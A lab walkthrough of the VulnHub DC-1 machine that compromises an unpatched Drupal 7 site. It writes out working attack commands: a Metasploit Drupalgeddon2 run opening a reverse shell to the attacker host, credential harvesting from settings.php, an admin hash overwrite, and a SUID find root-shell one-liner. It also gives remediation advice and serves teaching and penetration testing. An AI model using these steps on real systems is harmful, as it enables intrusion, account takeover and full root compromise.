# 🎯 DC-1 — Full Lab Walkthrough

> Medium-level offensive security lab focusing on web application enumeration, Drupal CMS exploitation via Drupalgeddon2, database credential harvesting, and Linux privilege escalation through SUID binary abuse.

⚠️ **Disclaimer:** All actions were performed on the deliberately vulnerable DC-1 VulnHub virtual machine in a controlled, isolated lab environment. Never attempt these techniques on systems you do not own or do not have explicit written permission to test.

---

## 🧪 Lab Setup

| Component       | Details                          |
|----------------|----------------------------------|
| Attacker        | Kali Linux (192.168.1.11)        |
| Target          | DC-1 (VulnHub)                   |
| Target IP       | 192.168.1.49                     |
| Hypervisor      | VirtualBox                       |
| Network         | Isolated Host-Only network       |

**Objective:** Start with no credentials, identify and exploit a vulnerable Drupal 7 installation to gain an initial foothold, harvest database credentials from the application config, escalate to Drupal admin via database manipulation, and finally escalate privileges to root using a misconfigured SUID binary.

---

## 📚 Table of Contents

1. Ports and Services
2. Phase 1 – Reconnaissance
3. Phase 2 – Enumeration
4. Phase 3 – Exploitation (Drupalgeddon2)
5. Phase 4 – Post-Exploitation & Credential Harvesting
6. Phase 5 – Privilege Escalation to Admin
7. Phase 6 – Root via SUID Abuse
8. Attack Chain Summary
9. Vulnerabilities Identified
10. Remediation Recommendations
11. Key Lessons Learned
12. Tools Used

---

## 1. Ports and Services

### What is a Port?

A port is a logical communication endpoint that allows a host to differentiate between multiple concurrent network connections. Services like SSH, HTTP, and RPC bind to specific port numbers, making port scanning one of the foundational steps in any penetration test.

### Ports Discovered on DC-1

```bash
nmap -sC -sV -p 22,80,111,40751 192.168.1.49
```

| Port      | Protocol | Service   | Version / Notes                              |
|-----------|----------|-----------|----------------------------------------------|
| 22/tcp    | TCP      | SSH       | OpenSSH 6.0p1 Debian 4+deb7u7               |
| 80/tcp    | TCP      | HTTP      | Apache 2.2.22 (Debian) — Drupal 7           |
| 111/tcp   | TCP      | rpcbind   | RPC #100000, versions 2–4                   |
| 40751/tcp | TCP      | status    | RPC #100024 (rpc.statd)                     |

Key observations from the scan:

- The HTTP server header revealed **Apache 2.2.22** — an old and unsupported version.
- Nmap's HTTP generator script confirmed **Drupal 7** from the meta generator tag.
- `robots.txt` disclosed 36 disallowed entries, leaking internal directory structure including `/includes/`, `/modules/`, `/scripts/`, and Drupal core files like `CHANGELOG.txt` and `INSTALL.txt`.
- The target MAC address `08:00:27:88:8B:78` confirmed a VirtualBox virtual NIC — consistent with a controlled lab VM.
- rpcbind on port 111 indicated potential NFS exposure, noted for later investigation.

---

## 2. Phase 1 – Reconnaissance

### Initial Nmap Scan

```bash
nmap -sV -sC -p 22,80,111,40751 192.168.1.49
```

The scan immediately identified Drupal 7 running on Apache 2.2.22. This combination is significant because Drupal 7 has two major unauthenticated remote code execution vulnerabilities — Drupalgeddon (CVE-2014-3704) and Drupalgeddon2 (CVE-2018-7600).

### Version Fingerprinting

Drupal's generator meta tag was confirmed by fetching the page source:

```bash
curl -s http://192.168.1.49/ | grep "meta name\|generator"
```

Output:
```html
<meta name="Generator" content="Drupal 7 (http://drupal.org)" />
```

A request for `CHANGELOG.txt` returned a Drupal-rendered 404 page — indicating the file was either removed or intercepted by Drupal's clean URL routing, a common hardening step. The meta generator tag and the unpatched Apache version were sufficient to confirm the target Drupal version family.

---

## 3. Phase 2 – Enumeration

### Exploit Identification

With Drupal 7 confirmed, searchsploit was used to identify applicable exploits:

```bash
searchsploit drupal 7
```

Relevant results:

| Exploit Title                                              | Path                        |
|------------------------------------------------------------|-----------------------------|
| Drupal 7.0 < 7.31 — Drupalgeddon SQL Injection (Add Admin) | php/webapps/34992.py        |
| Drupal < 7.58 — Drupalgeddon2 Remote Code Execution        | php/webapps/44449.rb        |
| Drupal < 7.58 — Drupalgeddon3 (Authenticated) RCE          | php/webapps/44557.rb        |

**Drupalgeddon2 (CVE-2018-7600)** was selected as the primary vector because:

- It is **unauthenticated** — no credentials required.
- It exploits the Drupal Form API's `#access_callback` property to execute arbitrary PHP before any authentication check runs.
- The Metasploit module `exploit/unix/webapp/drupal_drupalgeddon2` provides a stable meterpreter session.
- All Drupal 7 versions below 7.58 are affected — this lab VM had clearly never been patched.

### Web Enumeration Notes

The application used the default Bartik theme with no customisation — a strong indicator the instance was never hardened or maintained. JavaScript asset paths used a static cache-buster token (`?t=3c302aca`), a firmware/build fingerprint unique to this Drupal installation.

---

## 4. Phase 3 – Exploitation (Drupalgeddon2)

### Launching the Exploit

```bash
msfconsole
use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS 192.168.1.49
set LHOST 192.168.1.11
set LPORT 4444
run
```

**Result:** A PHP meterpreter session was opened as `www-data`.

```
[*] Meterpreter session 1 opened (192.168.1.11:4444 → 192.168.1.49:...)
```

### Session Verification

```bash
meterpreter > sysinfo
Computer    : DC-1
OS          : Linux DC-1 3.2.0-6-486 #1 Debian 3.2.102-1 i686
Meterpreter : php/linux

meterpreter > getuid
Server username: www-data
```

Key findings at this stage:

- **Kernel 3.2.0** — extremely outdated, multiple local privilege escalation exploits exist.
- **`www-data`** — Apache's process user, low privilege but sufficient for web file access.
- **i686 architecture** — 32-bit Debian system.

### Flag 1

After dropping to a shell and navigating the web root:

```bash
shell
cat /var/www/flag1.txt
```

```
Every good CMS needs a config file - and so do you.
```

The hint pointed directly at Drupal's main configuration file.

---

## 5. Phase 4 – Post-Exploitation & Credential Harvesting

### Drupal Configuration File

Flag 1's hint led immediately to `settings.php` — Drupal's core configuration file which stores database credentials in plaintext:

```bash
cat /var/www/sites/default/settings.php
```

### Flag 2 & Database Credentials Discovered

```php
/**
 * flag2
 * Brute force and dictionary attacks aren't the only ways to gain access.
 * What can you do with these credentials?
 */

$databases = array (
  'default' => array (
    'default' => array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host'     => 'localhost',
      'driver'   => 'mysql',
    ),
  ),
);
```

### Database Enumeration

MySQL was accessible only from localhost on the target. Connecting from inside the meterpreter shell:

```bash
mysql -u dbuser -pR0ck3t drupaldb
```

```sql
select name, pass from users;
```

| uid | name  | pass (Drupal SHA-512 hash)                                    |
|-----|-------|---------------------------------------------------------------|
| 0   |       |                                                               |
| 1   | admin | $S$DvQI6Y600iNeXRIeEMF94Y6FvN8nujJcEDTCP9nS5.i38jnEKuDR      |
| 2   | Fred  | $S$DWGrxef6.D0cwB5Ts.GlnLw15chRRWH2s1R3QBwC0EkvBQ/9TCGg      |

uid=1 (`admin`) is always the Drupal superadmin account.

---

## 6. Phase 5 – Privilege Escalation to Admin

### Hash Replacement Instead of Cracking

Flag 2 explicitly hinted: *"Brute force and dictionary attacks aren't the only ways to gain access."*

Rather than attempting to crack the Drupal SHA-512 hash (which is salted and computationally expensive), the database write access was abused to **replace** the admin hash with a known value.

Drupal's built-in password hashing script was used to generate a valid hash:

```bash
cd /var/www
php scripts/password-hash.sh admin123
```

Output:
```
hash: $S$DrQmwqFYFnh.bVJ6lfWy.f1DsYLSYYoJn6jUEyzPEVZ8lx4Zaakg
```

The hash was then written directly to the database:

```sql
update users set pass='$S$DrQmwqFYFnh.bVJ6lfWy.f1DsYLSYYoJn6jUEyzPEVZ8lx4Zaakg' where name='admin';
```

### Drupal Admin Login

```
URL:      http://192.168.1.49/user/login
Username: admin
Password: admin123
```

**Result:** Full Drupal administrator access confirmed.

### Flag 3

Flag 3 was found in Drupal content (node/2):

```
Special PERMS will help FIND the passwd - but you'll need to -exec that command
to work out how to get what's in the shadow.
```

This flag directly described the next privilege escalation technique — a SUID `find` binary abused with `-exec`.

---

## 7. Phase 6 – Root via SUID Abuse

### SUID Binary Enumeration

Back in the meterpreter shell, after upgrading to a stable TTY:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
find / -perm -u=s -type f 2>/dev/null
```

Full SUID binary list returned:

```
/bin/mount
/bin/ping
/bin/su
/bin/umount
/usr/bin/at
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/procmail
/usr/bin/find          ← CRITICAL
/usr/sbin/exim4
/usr/lib/pt_chown
/usr/lib/openssh/ssh-keysign
```

**`/usr/bin/find` has the SUID bit set** — it runs as its owner (root) regardless of who executes it.

### Exploiting SUID find

```bash
/usr/bin/find . -exec /bin/sh \; -quit
```

**Why this works:** `find` inherits root privileges via SUID. The `-exec` flag passes those privileges to the spawned shell. `-quit` exits after the first match, delivering a clean root shell immediately.

### Root Confirmation

```bash
# whoami
root
# id
uid=0(root) gid=0(root) groups=0(root)
```

### Final Flag

```bash
# cat /root/thefinalflag.txt
Well done!!!!
Hopefully you've enjoyed this and learned some new skills.
You can let me know what you thought of this little journey
by contacting me via Twitter - @DCAU7
```

---

## 8. Attack Chain Summary

1. Nmap scan identified **Drupal 7** on Apache 2.2.22 with SSH and rpcbind also exposed.
2. `searchsploit` confirmed **Drupalgeddon2 (CVE-2018-7600)** applicable to all Drupal 7 < 7.58.
3. Metasploit module `exploit/unix/webapp/drupal_drupalgeddon2` delivered a **meterpreter shell as `www-data`**.
4. `flag1.txt` hinted at the CMS config file → `settings.php` revealed **MySQL credentials** (`dbuser / R0ck3t`) and flag 2.
5. Connected to MySQL from inside the target → enumerated the `users` table → extracted the **admin password hash**.
6. Used `php scripts/password-hash.sh` to generate a valid Drupal hash for a known password → **overwrote the admin hash** via SQL update.
7. Logged into Drupal as `admin` → found **flag 3** hinting at SUID `find`.
8. Enumerated SUID binaries → confirmed `/usr/bin/find` is SUID root.
9. Ran `find . -exec /bin/sh \; -quit` → **instant root shell**.
10. Read `/root/thefinalflag.txt` — full compromise confirmed.

---

## 9. Vulnerabilities Identified

| # | Vulnerability / Misconfiguration                            | Severity | Impact                                        |
|---|-------------------------------------------------------------|----------|-----------------------------------------------|
| 1 | Drupal 7 < 7.58 — Drupalgeddon2 (CVE-2018-7600)            | Critical | Unauthenticated remote code execution         |
| 2 | Plaintext database credentials in `settings.php`            | High     | Full database access and admin account takeover |
| 3 | MySQL not network-isolated (localhost only, but no hardening)| Medium   | Credential pivot once foothold is established |
| 4 | Drupal admin hash replaceable via direct DB write           | High     | Authentication bypass without cracking        |
| 5 | SUID bit set on `/usr/bin/find`                             | Critical | Immediate privilege escalation to root        |
| 6 | Kernel 3.2.0 — end of life, no patches                     | High     | Multiple local privilege escalation vectors   |
| 7 | Apache 2.2.22 — end of life                                 | Medium   | Known unpatched vulnerabilities in web server |
| 8 | OpenSSH 6.0p1 — outdated                                    | Medium   | Historical CVEs including user enumeration    |

---

## 10. Remediation Recommendations

### Immediate Actions

1. **Update Drupal** to the latest stable release. Drupalgeddon2 has been patched since version 7.58 (March 2018). Running unpatched CMS software is the single highest-risk finding on this host.
2. **Remove or restrict the SUID bit** from `/usr/bin/find`:
   ```bash
   chmod u-s /usr/bin/find
   ```
3. **Rotate all credentials** exposed via `settings.php`. Database passwords should be unique to each service and environment.

### Application Hardening

1. Restrict file permissions on `settings.php` so only the web server process can read it:
   ```bash
   chmod 440 /var/www/sites/default/settings.php
   ```
2. Move sensitive configuration outside the web root where possible.
3. Enforce the principle of least privilege on database accounts — the Drupal DB user should have no ability to read or modify the `users` table outside of application-mediated requests.
4. Enable Drupal's security review module and apply its recommendations.

### System Hardening

1. **Audit all SUID binaries** regularly. Only system-required binaries should carry the SUID bit. Cross-reference against GTFOBins for any binary that can be abused.
2. **Upgrade the kernel and OS.** Debian Wheezy (kernel 3.2.0) reached end-of-life in May 2018. Upgrade to a supported Debian release.
3. Restrict rpcbind and NFS to internal administrative interfaces only, or disable if not required.
4. Implement SSH key-based authentication and disable password login to reduce brute-force exposure.

---

## 11. Key Lessons Learned

- **Unpatched CMS software is the most direct path to unauthenticated RCE.** Drupalgeddon2 has been public since 2018. A single `apt upgrade` would have prevented the initial foothold entirely.

- **Configuration files are high-value targets.** `settings.php` is a predictable, well-known path in every Drupal installation. Credential harvesting from config files is faster and more reliable than hash cracking — and works even when hashes are salted.

- **Direct database access removes the need to crack hashes.** When write access to the application database is available, overwriting a credential hash is faster, quieter, and more reliable than a brute-force or dictionary attack. Flag 2 made this point explicitly.

- **SUID misconfigurations provide instant root.** GTFOBins documents dozens of binaries that become root escalation vectors the moment the SUID bit is incorrectly applied. `find` is one of the most well-known. Regular SUID audits would catch this before an attacker does.

- **Attack chains succeed through compounding weaknesses.** No single vulnerability here required advanced exploitation skill. An outdated CMS, a readable config file, direct DB access, and a misconfigured binary combined into full root compromise in a linear chain — each step unlocked by the previous one.

---

## 🛠️ Tools Used

| Tool                  | Purpose                                                 |
|-----------------------|---------------------------------------------------------|
| `nmap`                | Service and version detection, script scanning          |
| `curl`                | Manual HTTP response analysis and endpoint probing      |
| `searchsploit`        | Local CVE and exploit database lookup                   |
| `msfconsole`          | Drupalgeddon2 exploitation and meterpreter delivery     |
| `mysql`               | Database enumeration and credential manipulation        |
| `php`                 | Drupal-native password hash generation                  |
| Browser               | Drupal admin login and content enumeration              |
| `find`                | SUID binary discovery and privilege escalation          |
| `python`              | PTY shell upgrade for stable interactive session        |

---

**Writeup by:** Rohsik A
**Lab Date:** May 2026
**Platform:** VulnHub — DC-1
**Author Twitter:** [@DCAU7](https://twitter.com/DCAU7)
